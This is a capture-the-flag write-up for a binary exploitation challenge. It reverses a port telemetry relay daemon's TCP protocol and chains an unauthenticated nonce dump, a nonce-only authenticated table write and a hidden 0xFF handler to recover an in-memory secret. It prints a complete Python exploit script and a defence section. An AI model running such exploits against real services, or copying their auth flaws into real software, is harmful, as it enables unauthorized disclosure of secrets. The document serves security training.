# Dead Reckoning — hidden berth handler behind a self-disclosed `getrandom()` token

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Grid Under Siege |
| **Category** | Binary Exploitation (BX) |
| **Difficulty** | Proficient · 130 pts |
| **Target** | `10.6.245.216:7731` — Kesselmaas telemetry relay daemon |
| **Flag** | `FLAG{a3f1c9e07b42d85f6c1e9ab74d02f318}` |

**Print edition:** [`pdf/dead-reckoning.pdf`](../pdf/dead-reckoning.pdf)


## TL;DR

The relay daemon speaks a four-byte-header binary protocol (`cmd`, `arg`, big-endian 16-bit length,
payload) and holds an operations commissioning secret only in process memory. Command `0x02` with a
zero length dumps a 256-byte session buffer whose first 16 bytes are a `getrandom()` nonce — with no
authentication. That same nonce is the *only* credential command `0x03` checks before copying attacker
bytes into the global berth table. Flipping one dword there enables berth code `0xFF`, a hidden
handler checked *before* the documented berth loop that returns the XOR-obfuscated secret from `.bss`.
Three frames on one connection, no memory corruption.

## The brief

> Kesselmaas Port Authority operates a proprietary telemetry relay daemon that coordinates berth and
> crane data across the port operations network — a Freight Corridor node, part of the physical spine
> the Relay runs for The Broadcaster, now answering to it. The daemon speaks a compact binary protocol
> over TCP and holds an operations commissioning secret exclusively in process memory; it is not
> served through any ordinary query. A copy of the stripped relay daemon binary is available at
> `~/relay_daemon` for offline analysis. Connect to the relay on TCP port 7731 and recover the
> commissioning secret.

**Flag format:** `FLAG{example_commissioning_secret}` · **Skills:** binary protocol reversing, static analysis, auth bypass

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.6.245.216:7731` (TCP) |
| Service | `relay_daemon` — stripped x86-64 PIE ELF, 14,552 bytes, `.text` only 0x765 bytes |
| Supplied artefacts | `~/relay_daemon` (offline); no protocol docs, credentials, or source |
| Credentials | none — the only credential is a per-connection `getrandom()` nonce the daemon generates itself |

The binary is small enough to read in one pass, and the brief hands it over — so the correct method
was static analysis first, black-box fuzzing never.

## Attack chain at a glance

```text
 [0] Frame format   cmd(1) arg(1) len(2 BE) + payload ; replies mirror it
      ▼
 [1] cmd 0x02, len 0         dumps the 256-byte session buffer at 0x40c0 UNAUTHENTICATED
      │  first 16 bytes = the getrandom() nonce that cmd 0x03 alone checks
      ▼
 [2] cmd 0x03                requires arg == nonce[0] and payload[0:16] == nonce
      │  then memcpy up to 0x84 bytes over the berth table at 0x40e0
      ▼
 [3] dword at offset 0x40 = 0xFF     arms berth code 0xFF, compared BEFORE the 16-entry walk
      │  that hidden branch strncpy's the secret from .bss:0x4040 and returns it
      └─▶ FLAG{a3f1c9e07b42d85f6c1e9ab74d02f318}
          (len > 0x84 trips __memcpy_chk and aborts the single-process daemon:
           the cap is the exploit, not an overflow)
```

## Reconnaissance

1. Fingerprint the artefact.

```bash
$ file relay_daemon
ELF 64-bit LSB pie executable, x86-64, dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2,
BuildID[sha1]=ec37afc169864b206305d27e4be09ddf7c9eb0e6, for GNU/Linux 3.2.0, stripped
```

**Read:** stripped and PIE, so the design has to be read off call sites, not symbol names.

2. Pull the vocabulary.

```bash
$ strings -a relay_daemon
relay listening / relay: getrandom failed / BERTH:%02X:%s / OFFLINE / UNKNOWN / OK / VACANT /
OCCUPIED / RESERVED
```

**Read:** no `system`/`execve`/`popen` import — this is an information-disclosure/authorisation
challenge, not a code-execution one. The imports that matter are `getrandom`, `memcmp`, `strncpy`,
`__memcpy_chk`, `__snprintf_chk`. On the arm64 Kali host the default `objdump` refuses this x86-64 ELF
(`can't disassemble for architecture UNKNOWN`) — use `x86_64-linux-gnu-objdump`.

3. Read the startup path. `main` is at `0x1499`. The bind port falls out of the `sockaddr` init:
`mov WORD PTR [rsp+0x62],0x331e` (i.e. `htons(7731)`). Startup then decodes a 38-byte blob out of
`.rodata:0x20c0` into `.bss:0x4040` with an `xor edx,0x5a` loop — the commissioning secret being
un-obfuscated into memory. In the *distributed* binary those 38 bytes are zero-filled, so the flag
genuinely cannot be read offline: the handout leaks the mechanism, not the value.

## The investigation

### Hypothesis 1 — the protocol is a frame codec with a hidden command

The frame reader at `0x18b2` reads a 4-byte header and decomposes it into `cmd` (byte 0), `arg` (byte
1) and a big-endian 16-bit length; the reply writer mirrors it. Dispatch on `cmd` gives the surface:
`0x01` berth query, `0x02` buffer dump, `0x03` authenticated update, anything else → `0xFF`+`ERR`.

### Hypothesis 2 — the credential is a `getrandom()` value used by `memcmp`

`memcmp(payload, buffer, 16)` against `getrandom` output is an authentication check. The question
became *where does `buffer` come from?* — and the answer was damning: the same global `0x40c0` that
`0x02` dumps unconditionally. The credential and the leak are the same object, so the check can never
be a barrier.

### Hypothesis 3 — the `0xFF` branch is a backdoor

The berth walk in `0x01` starts with `cmp r9b,0xff` *before* the 16-entry loop — only necessary if
`0xFF` is special. Following it found `cmp DWORD PTR [r15+0x40],0` (a gate) then `strncpy` from
`.bss:0x4040` — the decoded secret. The gate dword lives at berth-table offset `0x40`, which is inside
the range `0x03` writes. The loop is closed.

### Hypothesis 4 — the distributed binary's zeroed secret rules out offline extraction

The handout's 38-byte blob at `.rodata:0x20c0` is zero-filled in the distributed copy, so the flag
genuinely cannot be read offline — the handout documents the *mechanism* (XOR key `0x5a`, destination
`.bss:0x4040`) but not the value. That reframed the challenge: the value only exists in the live
process's memory, exactly as the brief said, and the only way to it is through the hidden `0xFF`
handler on the running instance.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Chase the `0x03` length check as an overflow | `__memcpy_chk(dst=0x40e0, len, destlen=0x84)` aborts the whole daemon at `len > 0x84` | Oversize lengths are a self-DoS, not an exploit |
| Query `0xFF` before arming the gate | returns the 7-byte `OFFLINE` sentinel | The gate is real and starts false |
| Hunt for a `system`/`ctx.callback` shell | no such import exists | Objective is a *read*, not code execution |
| Assume the nonce is a global shared secret | it is regenerated per `accept()` | Steps 1–3 must share one connection |

The common thread: every failed idea assumed a memory-safety or code-exec vector where the binary
offered neither. The win came from treating the protocol as an authorisation design, not a crash
surface.

## The breakthrough

The decisive observation was the ordering of the comparison in `0x01`: `0xFF` is checked *before* the
documented berth loop. A hidden handler sitting ahead of a lookup table is a backdoor by construction —
and the fact that `0x03` writes `[0x40e0 .. 0x4163]` (132 bytes) meant the gate dword at `+0x40` was
reachable with a single authenticated frame. The 38-byte reply length then matched the 38-byte blob
decoded at startup, confirming the handler returned the real object rather than a stale buffer.

## Exploitation

One TCP connection, three frames. The frame codec:

```text
request : [cmd:1][arg:1][length:2 BE][payload:length]
response: [type:1][ 0 :1][length:2 BE][payload:length]
```

### Step 1 — leak the session nonce

```text
[*] cmd 0x02 (len 0) -> type=0x81 len=256
[+] session nonce = ee45131f25c301004f850a13eef89b0d
```

`0x02` with a zero length jumps straight to a 256-byte write of the session buffer — 16 random bytes
then zeros — with no authentication at all.

### Step 2 — authenticated berth update, enable `0xFF`

```python
body = bytearray(0x84)
body[0:16]    = nonce                 # satisfy memcmp(payload, nonce, 16)
body[0x40:0x44] = b"\x01\x00\x00\x00" # arm the 0xFF gate at 0x40e0+0x40
frame(0x03, nonce[0], bytes(body))    # arg must equal nonce[0]
```

```text
[*] cmd 0x03 -> type=0x82 payload=b'OK'
```

### Step 3 — read the commissioning secret

```text
[*] cmd 0x01 payload=b'\xff' -> type=0x80 len=38
[+] SECRET: FLAG{a3f1c9e07b42d85f6c1e9ab74d02f318}
```

### Full exploit

```python
import socket, struct

HOST, PORT = "10.6.245.216", 7731

def frame(cmd, arg, payload=b""):
    return struct.pack(">BBH", cmd, arg, len(payload)) + payload

def recv_exact(s, n):
    buf = b""
    while len(buf) < n:
        d = s.recv(n - len(buf))
        if not d:
            raise EOFError
        buf += d
    return buf

def read_frame(s):
    rtype, rarg, rlen = struct.unpack(">BBH", recv_exact(s, 4))
    return rtype, rarg, (recv_exact(s, rlen) if rlen else b"")

s = socket.create_connection((HOST, PORT), timeout=10)
s.settimeout(10)

s.sendall(frame(0x02, 0x00))                      # 1. unauthenticated nonce dump
rtype, _, dump = read_frame(s)
nonce = dump[:16]

body = bytearray(0x84)
body[0:16] = nonce                                # satisfy memcmp(payload, nonce, 16)
body[0x40:0x44] = b"\x01\x00\x00\x00"             # arm the 0xFF handler
s.sendall(frame(0x03, nonce[0], bytes(body)))     # 2. authenticated update
rtype, _, resp = read_frame(s)
assert rtype == 0x82 and resp == b"OK"

s.sendall(frame(0x01, 0x00, b"\xff"))             # 3. hidden berth
rtype, _, secret = read_frame(s)
print(secret.decode())
```

A rerun against a fresh connection rotates the nonce (`ffc86cc5…`) but not the flag, confirming the
nonce is per-connection and the secret is static.

## Capturing the flag

```text
FLAG{a3f1c9e07b42d85f6c1e9ab74d02f318}
```

We validated it by the reply's `len=38`, which matches the 38-byte XOR blob decoded at startup, and by
the control queries on the same instance: `code=01→BERTH:01:VACANT`, `code=42→UNKNOWN`, and `code=FF`
returning the flag only after the gate was armed — the exact behaviour the static analysis predicted.

## How we solved it — reasoning

- **Read the binary before sending a byte.** A 0x765-byte `.text` gave the command set, port and frame
  codec in minutes. Two strings did the most work: `relay: getrandom failed` proved the secret material
  was PRNG-generated rather than compiled in, and `BERTH:%02X:%s` announced a numeric-keyed lookup —
  the natural place for a hidden entry.
- **The absence of `system` re-aimed the attack.** With pure socket/mem/string imports there is no shell
  to reach; the objective is a read, and the real question is "what does this program consider a
  credential?".
- **`getrandom` + `memcmp` in one binary is the giveaway.** The credential and the leak are the same
  buffer, so the check verifies only that the client can read memory the server volunteers.
- **We deliberately did not chase the overflow.** The fortified `memcpy` aborts the whole
  single-process daemon at `n > 0x84`, so oversize lengths are a self-DoS; `len = 0x84` is *exactly*
  the table size — one clean frame rewrites the structure and the gate with it. Recognising the check
  as a *cap* rather than a bug saved an hour of ROP that could not have worked.
- **The `0xFF` branch was found by asking why the comparison is ordered that way.** A branch checked
  before the documented loop is a backdoor; the initial `OFFLINE` reply proves the gate is real, and
  `0x03`'s write range proves it is reachable.
- **The 38-byte length closed the loop.** `.rodata:0x20c0` is 38 bytes and the reply came back at
  `len=38`, confirming the handler returned the intended object.
- **The XOR decode is the whole "secret is in memory" story.** The value is un-obfuscated into `.bss` at
  startup and never written elsewhere; the distributed binary's zeroed blob is why a static `strings`
  or a diff of the handout yields nothing, and why the live process — not the artefact — is the only
  source of truth.

## Traps and gotchas

- **The nonce is regenerated per `accept()`** — steps 1–3 must share one connection.
- **The berth table is global `.bss`** — once any client arms the `0xFF` gate it stays armed for the
  process lifetime, which is why a later connection can read the flag with step 3 alone.
- **Avoid `len > 0x84` on `0x03`** — `__memcpy_chk` aborts the daemon for *every* client, not just you.
- **Default `objdump` on arm64 cannot disassemble x86-64** — use `x86_64-linux-gnu-objdump`.
- **Big-endian length, unlike some sibling daemons in this event** — `shl eax,0x8` before `or bx,ax`.
- **The nonce is disclosed before it is checked** — `0x02` has no auth gate at all; any fix must gate
  both the dump *and* the update, not just the update.

## Defending against this

- **Do not reuse a nonce as an authorisation token.** The token should be a real per-session secret
  issued out-of-band, never readable by an unaudited command in the same protocol.
- **Require the nonce *and* a separate long-term secret** — `memcmp` against a single 16-byte PRNG value
  is trivially satisfiable once the value is disclosed.
- **Never place an undocumented command ahead of the dispatch table.** Enumerate the command set from a
  single source of truth and reject out-of-range codes with the same `ERR` path as unknown verbs.
- **Put the secret behind an access-control check on the *handler*, not a mutable flag.** The gate dword
  is attacker-writable state; the read of the secret should require an independent, non-mutating
  capability.
- **Decode secrets lazily and wipe them.** The XOR-to-cleartext at startup means the plaintext sits in
  `.bss` for the process lifetime; hold it encrypted and decrypt only inside the authorised handler.

## Appendix — command table

| cmd | arg | length | behaviour |
|---|---|---|---|
| `0x01` | – | 1 | berth query; `payload[0]` vs 16 codes → `BERTH:%02X:<VACANT/OCCUPIED/RESERVED>` or `UNKNOWN`; `0xFF` → secret when gate set |
| `0x02` | 0 | 0 | `0x81` + 256-byte buffer dump (no auth) |
| `0x02` | `nonce[0]` | >0 | same dump, gated on `arg == nonce[0]` |
| `0x03` | `nonce[0]` | 0x10–0x84 | requires `arg==nonce[0]` and `memcmp(payload,nonce,16)==0`, then `memcpy(0x40e0,payload,len)`; `0x82`+`OK` |
| other | – | – | `0xFF` + `ERR` |

## Tags

`binary-protocol-reversing`, `tcp`, `getrandom`, `auth-bypass`, `information-disclosure`, `stripped-elf`, `hidden-command`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(`10.6.245.216`), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
